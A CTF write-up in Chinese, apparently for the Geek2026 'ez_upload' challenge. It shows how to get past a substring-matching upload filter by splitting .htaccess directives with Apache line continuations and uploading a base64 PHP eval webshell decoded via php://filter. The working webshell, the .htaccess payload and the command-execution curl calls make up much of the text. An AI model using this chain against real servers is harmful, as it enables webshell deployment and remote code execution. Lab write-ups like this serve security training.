---
title: ez_upload —— Apache 续行符拆词绕过配置指令过滤
categories:
  - CTF
  - Geek2026
tags:
  - 文件上传
  - htaccess
  - WAF绕过
  - Apache
  - php filter
description: >-
  白名单只查四个字符串，用 Apache 续行符把 php_value 和 auto_prepend_file 各拆成两行即可绕过；
  再让 filter 解码落盘的 base64 木马，拿到 shell。
abbrlink: b8e7d505
date: 2026-12-15 17:53:00
updated: 2026-12-18 20:00:00
---

> **TL;DR**：WAF 是四段 `strpos`，只查 `<`、`php_value`、`auto_prepend_file`、`auto_append_file`。木马编码成 base64 躲掉 `<`；配置指令用 Apache 的续行符 `\` 加真实换行拆成两行，让 `strpos` 匹配不到完整单词、Apache 却仍能拼回原指令。最后让 filter 解码落盘的木马并执行。

## 题目信息

| 项目 | 内容 |
| --- | --- |
| 题型 | 文件上传 |
| 考点 | 内容检测绕过、`.htaccess` 配置注入、Apache 续行符、`php://filter` |
| 环境 | Apache 2.4.54 (Debian) + PHP，`AllowOverride` 开启 |
| 关键绕过 | 续行符拆词 + base64 编码 |
| 靶场 | `chal.example.lab`（已下线） |

<!-- more -->

## 考点分析

页面是一个只查内容的上传框。**后缀名根本不在检测范围内**——`.php` 可以直接落盘，真正被拦的是文件内容里的特定字符串。

所以这道题的本质不是"怎么上传 php 文件"，而是两件事：

1. 怎么让 PHP 代码过内容检测；
2. 怎么让服务器把"过检后的非 PHP 文本"还原成可执行代码。

第一件用 base64 编码解决，第二件靠 `.htaccess` 注入 `auto_prepend_file` + filter 解决。难点全在绕开 WAF 对配置指令关键字的匹配。

## Dead ends（走不通的路）

这些是我实际试过并失败的，记下来是为了下次别再试。

**1. 直接上传木马被拦，但状态码会骗人**

```bash
curl -s -X POST "$URL" -F "file=@shell.php" -F "submit=x" -o resp.html -w "%{http_code}"
# 200
```

HTTP 返回 200，看起来像成功了。但页面正文里是：

```text
[WAF 拦截] 检测到恶意字符 `<`，上传被拒绝！
```

我把状态码当判据，在这里判断失误了很多轮。**这道题拦截时 HTTP 始终是 200，唯一可靠判据是页面 `.msg` 区的回显**。

**2. 逐个特征缩小，确认拦的是 `<` 本身**

用带唯一标记的内容测试落盘情况：

```bash
# 含 < 的内容，页面回显拦截，文件不在目录里
printf '<?php echo 1; ?>' > p.php
printf '<' > p_lt.php
# 不含 < 的内容，正常落盘
printf 'no angle here' > p_plain.php
```

结论：任何位置出现 `<` 都拦，包括单个字符和放在文件末尾的情况。不是拦 `eval`、`$_POST` 这些组合，就是拦 `<`。

**3. 常见 WAF 绕过手法全部失败**

改 `Content-Type` 为 `application/octet-stream`、加 `\x00` 前缀、`Transfer-Encoding: chunked`、HTTP 参数污染（两个 `file` 字段）——都没能让含 `<` 的文件落盘。因为检测发生在服务端读取临时文件内容之后（`file_get_contents($tmp_name)`），请求层面的变形改变不了文件内容。

**4. 以为 `auto_prepend_file` 在 FPM 下不生效**

我一度把指令拆成裸的 `auto_prepend_file "..."`，结果所有文件都返回 500。原因是漏了 `php_value` 前缀——Apache 不认识裸指令，配置解析直接失败。不是 FPM 的问题。**保留 `php_value` 是关键。

**5. 只拆一个关键词不够**

先拆 `auto_prepend_file` 时，`php_value` 仍然被拦。源码证实这是两个独立的 `strpos` 判断，必须分别拆。

## Solution

### 第一步：确认上传接口的行为

表单有两个字段：`file` 和 `submit`。**不带 `submit` 字段时请求返回 200 但什么都不做**——这是笔记里没提、我最初卡住的地方。

```bash
curl -s -X POST "$URL" \
  -F "file=@test.txt" \
  -F "submit=x"        # 必须有，否则上传逻辑根本不执行
```

回显给出保存路径：

```text
上传成功！文件保存于: uploads/test.txt
```

同时 `uploads/` 目录可直接列出，能看到刚上传的文件。**这提示 `.htaccess` 可能有用**——目录可列通常意味着 `AllowOverride` 没有完全关闭。

### 第二步：确认要绕的是哪些字符串

直接传 `.htaccess`，把想要的指令写进去，看页面回显：

```apache
AddType application/x-httpd-php .txt
php_value auto_prepend_file "php://filter/convert.base64-decode/resource=shell.txt"
```

页面回显：

```text
[WAF 拦截] 检测到 php_value 敏感配置指令，上传被拒绝！
```

拿到 shell 后读源码，确认 WAF 的全部逻辑就这些：

```php
$content = file_get_contents($tmp_name);
$content_lower = strtolower($content);

if (strpos($content, '<') !== false) {                    // 拦 <
    $message = "[WAF 拦截] 检测到恶意字符 `<`...";
}
elseif (strpos($content_lower, 'php_value') !== false) {   // 拦 php_value
    $message = "[WAF 拦截] 检测到 php_value 敏感配置指令...";
}
elseif (strpos($content_lower, 'auto_prepend_file') !== false) {
    $message = "[WAF 拦截] 检测到 auto_prepend_file 敏感配置指令...";
}
elseif (strpos($content_lower, 'auto_append_file') !== false) {
    $message = "[WAF 拦截] 检测到 auto_append_file 敏感配置指令...";
}
```

四个 `strpos`，全是子串匹配，没有正则、没有转义归一化。**这类检测的通用弱点就是"把单词拆开"**——只要服务器最终还能把拆开的片段拼回原指令。

### 第三步：用 Apache 续行符拆词

Apache 配置里，行尾的 `\` 表示续行：解析配置时会把 `\` 和后面的换行符去掉，把两行拼成一条指令。注意这是**反斜杠 `\`，不是斜杠 `/`**——我的原始笔记写的"/做换行符"是看错字符了。

把两个关键词各拆一处：

```apache
AddType application/x-httpd-php .txt
php_val\
ue auto_pre\
pend_file "php://filter/read=convert.base64-decode/resource=shell.txt"
```

WAF 看到的是三行，`strpos('php_value')` 和 `strpos('auto_prepend_file')` 都匹配不到；Apache 解析时拼回：

```apache
php_value auto_prepend_file "php://filter/read=convert.base64-decode/resource=shell.txt"
```

上传这份 `.htaccess`，回显是"上传成功"。

> 顺带说明：怎么知道续行符这条路可行？访问一个不存在的目录，报错页会泄露 `Apache/2.4.54 (Debian)`。带着确切版本号去查配置解析特性，比泛泛搜"htaccess 绕过"有效得多。这一步是原笔记的思路，实测有效。

### 第四步：base64 木马落盘

PHP 代码必须以 `<?php` 开头，含 `<`，过不了第一道检测。base64 编码后只剩字母数字和 `+/=`，可以直接落盘：

```bash
printf '%s' '<?php @eval($_POST["x"]);?>' | base64 -w0 > shell.txt
# PD9waHAgQGV2YWwoJF9QT1NUWyJ4Il0pOz8+
curl -s -X POST "$URL" -F "file=@shell.txt" -F "submit=x"
```

此时 `.htaccess` 的 `AddType` 让 `.txt` 走 PHP 解析器，`auto_prepend_file` 又让每个 PHP 脚本执行前先 include 那个 filter——filter 把 `shell.txt` 的 base64 解码成真正的木马，作为 prepend 代码执行。

先用无害 payload 验证机制是否打通：

```bash
printf '%s' '<?php echo "EXEC_OK_123"; ?>' | base64 -w0 > simple.txt
# 上传并让 .htaccess 指向 simple.txt 后：
curl -s "$URL/uploads/simple.txt"
# EXEC_OK_123PD9waHAgZWNobyAiRVhFQ19PS18xMjMiOyA/Pg==
```

输出开头的 `EXEC_OK_123` 就是 prepend 的代码执行结果，后面那串是 `.txt` 自身的 base64 原文被当作 HTML 输出。**看到这个就说明链路通了**。

### 第五步：拿 flag

换成真正的木马后直接执行命令：

```bash
curl -s -X POST "$URL/uploads/shell.txt" -d 'x=system("id");'
# uid=33(www-data) gid=33(www-data) groups=33(www-data)

curl -s -X POST "$URL/uploads/shell.txt" -d 'x=system("ls -la /");'
# -r--r--r-- 1 root root 42 ... /flag

curl -s -X POST "$URL/uploads/shell.txt" -d 'x=system("cat /flag");'
# SYC{4f57...1447}
```

`www-data` 权限就能读 `/flag`，不需要提权。

### 关于"官方 WP 步骤冗余"

笔记里写了"不拦 php 后缀，没必要 `AddType`，直接包含一下 php 就好，实测跑通"。我复测确认**这个结论是对的**：把 base64 木马存成 `shell.php`，`.htaccess` 里只保留拆行的 `php_value auto_prepend_file`，不带 `AddType`，一样能执行。因为 `.php` 本来就会被 Apache 交给 PHP 解析，不需要 `AddType` 多此一举。

但"直接包含一下 php"这个说法容易误导：**含 `<` 的原始 php 木马依然被拦**，落盘的仍然是 base64 编码后的文本，解码这一步省不掉。

## Flag

```
SYC{4f57...1447}
```

## Lessons learned

1. **状态码不是判据**。被 WAF 拦时 HTTP 仍返回 200，必须看响应正文里的提示。这是本题浪费最多时间的地方。
2. **子串匹配的 WAF 用拆词打**。`strpos` 不管转义和语义，只匹配连续字符串；而 Apache 的续行符正好提供了"传输时拆开、解析时拼回"的通道。这个模式可以迁移到所有基于字符串匹配的过滤器。
3. **拆词要拆全**。有两个独立判断就得拆两处，只拆一个照样拦；拆的时候还得保留指令前缀，否则变成非法指令直接 500。
4. **`<` 是内容检测题的高频黑名单项**。看到它先想编码落盘 + 服务端解码执行（`php://filter`、`auto_prepend_file`），不要陷在请求层的 MIME、null 字节这类变形上——检测读的是落盘前的临时文件内容。
5. **拿不准笔记结论就实测**。这次验证了"不用 AddType"成立，也纠正了"`/` 换行"的笔误。笔记的价值在于流程，不在于每个细节都准确。

## 补充：伪协议开关的影响

做题时顺带理清了两个配置，容易混淆：

- `allow_url_include=1` 才能用 `data://`、`php://input` 这类**在请求里现造代码**的协议。本题 `allow_url_include=0`，所以 data 协议写一次性木马失败。
- `php://filter` 是 PHP 内部的流过滤器，对**已存在的本地流**做编码转换，不受 `allow_url_include` 限制。
- `allow_url_fopen` 只影响 `data` / `http` / `https` / `ftp` 等远程拉取协议；`file` / `php` / `zip` 不受影响。
- `.htaccess` 改不动 `php.ini` 的系统级配置，别指望靠它打开 `allow_url_include`。
